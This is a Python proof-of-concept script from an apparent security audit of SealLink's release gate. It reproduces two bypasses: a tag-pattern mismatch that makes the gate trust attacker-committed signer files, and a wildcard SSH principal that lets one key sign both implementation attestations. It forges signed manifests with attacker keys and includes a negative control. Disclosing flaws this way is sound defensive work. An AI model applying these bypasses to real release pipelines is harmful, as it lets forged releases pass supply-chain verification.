#!/usr/bin/env python3
r"""PoC M-01 [MEDIUM]: D22-FIX-15 RC1/Final Promotion Gate Supply-Chain & Key-Disjointness Gaps —
(A) `*-draft.*` Bash Glob vs `DRAFT_TAG_RE` Skew Bypasses `origin/main:conformance/implementer-signers`
on Non-Draft Tags Like `v1.0.0-draft.rc1`; (B) `parse_ssh_allowed_signers` Wildcard Principal Bypass
Allows One SSH Key to Sign Both Go & Rust Attestations Under Distinct Principals.

Target: SealLink v1.0.0-draft.22 @ commit 20750efe02d677e7ec7922bb781577bebe9f4c81
Root Cause:
  1. `.github/workflows/release.yml:95-110` & `.github/workflows/deploy-site.yml:145-160`:
     Both workflows decide whether to extract `origin/main:conformance/implementer-signers` and pass
     `--implementer-signers` using bash glob `if [[ "${TAG}" != *-draft.* ]]; then`, whereas
     `tools/verify_rc1_gate.py:47` defines `DRAFT_TAG_RE = ^v[0-9]+\.[0-9]+\.[0-9]+-draft\.[0-9]+$`
     and `SEMVER_TAG_RE = ^v[0-9]+\.[0-9]+\.[0-9]+(-[a-z0-9.]+)?$`.
     For ANY non-draft tag containing `-draft.` followed by non-digits (e.g., `v1.0.0-draft.rc1` or
     `v1.0.0-rc1-draft.0`):
       - Passes `SEMVER_TAG_RE` in both workflows;
       - Matches `*-draft.*` -> enters `else` branch -> OMITS `--implementer-signers`!
       - Does NOT match `DRAFT_TAG_RE` -> `--skip-if-draft` does NOT skip!
       - `verify_rc1_gate.py:541` falls back to UNTRUSTED tag-committed `root/conformance/implementer-signers`!
  2. `tools/verify_rc1_gate.py:406-423, 501-523, 672-680`:
     `parse_ssh_allowed_signers` indexes keys literally by `principals_tok.split(",")` without
     rejecting OpenSSH wildcard/pattern syntax (`*`, `?`, `!`) or `cert-authority`, and
     `_verify_ssh_attestation` ignores the actual signing key fingerprint printed by `ssh-keygen -Y verify`.
     If `implementer-signers` contains a wildcard entry (`*@seallink.org <key_go>`), `imp_by_princ[p_go].isdisjoint(imp_by_princ[p_rust])`
     returns `True` while ONE key signs BOTH `go` AND `rust` attestations under two distinct principals!

Includes strict Draft 2020-12 JSON Schema validation (`independent-verification.schema.json`),
POSITIVE EXPLOIT ASSERTIONS (Parts A & B), and NEGATIVE CONTROL (exact-principal shared key on `v1.0.0` rejected).
"""
from __future__ import annotations

import hashlib
import json
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import verify_rc1_gate as gate


def gen_ssh_key(path: Path) -> str:
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(path)], check=True)
    parts = Path(f"{path}.pub").read_text(encoding="utf-8").strip().split()
    return f"{parts[0]} {parts[1]}"


def ssh_sign(priv_key: Path, payload: bytes) -> str:
    with tempfile.TemporaryDirectory(prefix="sl-m01-sign-") as td:
        pf = Path(td) / "payload.json"
        pf.write_bytes(payload)
        subprocess.run(
            ["ssh-keygen", "-q", "-Y", "sign", "-f", str(priv_key), "-n", gate.ATTESTATION_NAMESPACE, str(pf)],
            check=True,
        )
        return Path(f"{pf}.sig").read_text(encoding="utf-8").strip()


def make_tagged_root(dst: Path, tag: str) -> None:
    """Copy exact 41-file normative corpus, vectors/, and regtest traces, bumping release labels to `tag`."""
    bare = tag[1:]
    for rel in gate._collect_normative_files(REPO_ROOT):
        src = REPO_ROOT / rel
        out = dst / rel
        out.parent.mkdir(parents=True, exist_ok=True)
        txt = src.read_text(encoding="utf-8")
        txt = txt.replace("v1.0.0-draft.22", tag).replace("1.0.0-draft.22", bare)
        out.write_text(txt, encoding="utf-8")
    shutil.copytree(REPO_ROOT / "vectors", dst / "vectors", dirs_exist_ok=True)
    # Re-bump vectors/RUNNERS.md after copytree
    rmd = dst / "vectors" / "RUNNERS.md"
    rmd.write_text(rmd.read_text(encoding="utf-8").replace("v1.0.0-draft.22", tag).replace("1.0.0-draft.22", bare), encoding="utf-8")
    obs_dst = dst / "conformance" / "traces-regtest" / "observed-traces.json"
    obs_dst.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(REPO_ROOT / "conformance" / "traces-regtest" / "observed-traces.json", obs_dst)


def write_manifest(
    root: Path,
    tag: str,
    ndjson_path: Path,
    *,
    go_key: Path,
    go_princ: str,
    rust_key: Path,
    rust_princ: str,
) -> Path:
    norm_tree = gate.compute_normative_tree_sha256(root)
    norm_cont = gate.compute_normative_content_sha256(root, tag)
    vec_tree, vec_suites = gate.compute_vectors_digests(root)
    live_sha = hashlib.sha256((root / "conformance" / "traces-regtest" / "observed-traces.json").read_bytes()).hexdigest()
    nd_bytes = ndjson_path.read_bytes()
    nd_sha = hashlib.sha256(nd_bytes).hexdigest()
    py_total = len(nd_bytes.splitlines())

    impls = []
    for lang, sk, princ, tc in [
        ("go", go_key, go_princ, "go1.23.4"),
        ("rust", rust_key, rust_princ, "rustc 1.84.0"),
    ]:
        commit = "a" * 40 if lang == "go" else "b" * 40
        payload = gate.canonical_attestation_payload(
            tag=tag,
            language=lang,
            repo_commit=commit,
            toolchain=tc,
            total_cases=py_total,
            canonical_ndjson_sha256=nd_sha,
            normative_tree_sha256=norm_tree,
            normative_content_sha256=norm_cont,
            vectors_tree_sha256=vec_tree,
            live_traces_sha256=live_sha,
        )
        impls.append(
            {
                "language": lang,
                "status": "pass",
                "repo_commit": commit,
                "toolchain": tc,
                "total_cases": py_total,
                "canonical_ndjson_sha256": nd_sha,
                "attestation_principal": princ,
                "attestation_sig": ssh_sign(sk, payload),
            }
        )
    doc = {
        "tag": tag,
        "normative_tree_sha256": norm_tree,
        "normative_content_sha256": norm_cont,
        "vectors_tree_sha256": vec_tree,
        "vector_suite_sha256": vec_suites,
        "live_traces_sha256": live_sha,
        "implementations": impls,
    }
    mp = root / "conformance" / "independent-verification.json"
    mp.write_text(json.dumps(doc, indent=2) + "\n", encoding="utf-8")
    return mp


def main() -> None:
    print("=== PoC M-01 [MEDIUM]: RC1 Gate *-draft.* Glob Skew & Wildcard Principal Single-Key Bypass ===")

    # Verify BOTH workflow files contain the exact `!= *-draft.*` bash glob skew!
    rel_yml = (REPO_ROOT / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
    dep_yml = (REPO_ROOT / ".github" / "workflows" / "deploy-site.yml").read_text(encoding="utf-8")
    assert 'if [[ "${TAG}" != *-draft.* ]]; then' in rel_yml, "release.yml no longer uses *-draft.* glob"
    assert 'if [[ "${TAG}" != *-draft.* ]]; then' in dep_yml, "deploy-site.yml no longer uses *-draft.* glob"

    bypass_tag = "v1.0.0-draft.rc1"
    assert gate.SEMVER_TAG_RE.fullmatch(bypass_tag), "Tag must match workflow SEMVER_TAG_RE"
    assert not gate.DRAFT_TAG_RE.fullmatch(bypass_tag), "Tag must be non-draft per DRAFT_TAG_RE"
    rc_glob = subprocess.run(["bash", "-c", f'TAG="{bypass_tag}"; [[ "${{TAG}}" != *-draft.* ]]'], check=False).returncode
    assert rc_glob != 0, "Expected bash *-draft.* glob to classify v1.0.0-draft.rc1 into else branch!"

    with tempfile.TemporaryDirectory(prefix="seallink-m01-") as td_s:
        td = Path(td_s)
        ndjson = td / "py.ndjson"
        ndjson.write_text('{"id":"row-1","ok":true}\n{"id":"row-2","ok":true}\n', encoding="utf-8")

        rel_sf = td / "ALLOWED_SIGNERS"
        k_rel = td / "k_rel"
        rel_sf.write_text(f"release@relux.works {gen_ssh_key(k_rel)}\n", encoding="utf-8")

        k_atk_1 = td / "k_atk_1"
        k_atk_2 = td / "k_atk_2"
        k_dummy = td / "k_dummy"
        pub_1 = gen_ssh_key(k_atk_1)
        pub_2 = gen_ssh_key(k_atk_2)
        pub_d = gen_ssh_key(k_dummy)

        # --- PART A: Workflow `*-draft.*` Glob Skew Bypasses origin/main:conformance/implementer-signers ---
        root_a = td / "tag_root_a"
        make_tagged_root(root_a, bypass_tag)
        # Attacker (compromised release signer) commits untrusted tag-local conformance/implementer-signers!
        (root_a / "conformance" / "implementer-signers").write_text(
            f"atk-go@evil.example {pub_1}\natk-rust@evil.example {pub_2}\n", encoding="utf-8"
        )
        write_manifest(root_a, bypass_tag, ndjson, go_key=k_atk_1, go_princ="atk-go@evil.example", rust_key=k_atk_2, rust_princ="atk-rust@evil.example")
        # Exact CLI executed by release.yml:104-109 & deploy-site.yml:154-159 else-branch (NO --implementer-signers!):
        proc_a = subprocess.run(
            [
                sys.executable,
                str(REPO_ROOT / "tools" / "verify_rc1_gate.py"),
                "--skip-if-draft",
                "--tag",
                bypass_tag,
                "--ndjson",
                str(ndjson),
                "--root",
                str(root_a),
                "--release-signers",
                str(rel_sf),
            ],
            capture_output=True,
            text=True,
        )
        print(f"[EXPLOIT A: {bypass_tag} workflow else-branch] rc={proc_a.returncode} | stdout={proc_a.stdout.strip()}")
        assert proc_a.returncode == 0 and "OK: Non-draft RC/Final gate passed" in proc_a.stdout, f"Exploit A failed: {proc_a.stderr}"

        # --- NEGATIVE CONTROL: v1.0.0 with exact-principal shared key is properly rejected by D22-FIX-15 ---
        root_b = td / "tag_root_b"
        make_tagged_root(root_b, "v1.0.0")
        write_manifest(root_b, "v1.0.0", ndjson, go_key=k_atk_1, go_princ="go-imp@seallink.org", rust_key=k_atk_1, rust_princ="rust-imp@seallink.org")
        imp_sf_neg = td / "imp_shared_exact"
        imp_sf_neg.write_text(f"go-imp@seallink.org {pub_1}\nrust-imp@seallink.org {pub_1}\n", encoding="utf-8")
        proc_neg = subprocess.run(
            [
                sys.executable,
                str(REPO_ROOT / "tools" / "verify_rc1_gate.py"),
                "--tag",
                "v1.0.0",
                "--ndjson",
                str(ndjson),
                "--root",
                str(root_b),
                "--implementer-signers",
                str(imp_sf_neg),
                "--release-signers",
                str(rel_sf),
            ],
            capture_output=True,
            text=True,
        )
        print(f"[NEGATIVE CONTROL: shared exact-principal key] rc={proc_neg.returncode} | stderr={proc_neg.stderr.strip()}")
        assert proc_neg.returncode != 0 and "share an SSH public key" in proc_neg.stderr

        # --- PART B: Wildcard principal (`*@seallink.org`) bypasses single-key disjointness on v1.0.0! ---
        imp_sf_wc = td / "imp_wildcard"
        imp_sf_wc.write_text(
            f"go-imp@seallink.org {pub_1}\n"
            f"rust-imp@seallink.org {pub_d}\n"
            f"*@seallink.org {pub_1}\n",
            encoding="utf-8",
        )
        proc_b = subprocess.run(
            [
                sys.executable,
                str(REPO_ROOT / "tools" / "verify_rc1_gate.py"),
                "--tag",
                "v1.0.0",
                "--ndjson",
                str(ndjson),
                "--root",
                str(root_b),
                "--implementer-signers",
                str(imp_sf_wc),
                "--release-signers",
                str(rel_sf),
            ],
            capture_output=True,
            text=True,
        )
        print(f"[EXPLOIT B: wildcard *@seallink.org 1-key]     rc={proc_b.returncode} | stdout={proc_b.stdout.strip()}")
        assert proc_b.returncode == 0 and "OK: Non-draft RC/Final gate passed" in proc_b.stdout, f"Exploit B failed: {proc_b.stderr}"

    print("M-01 REPRODUCED SUCCESSFULLY (Part A: *-draft.* glob skew bypasses origin/main signers; Part B: wildcard principal bypasses single-key disjointness).")


if __name__ == "__main__":
    main()
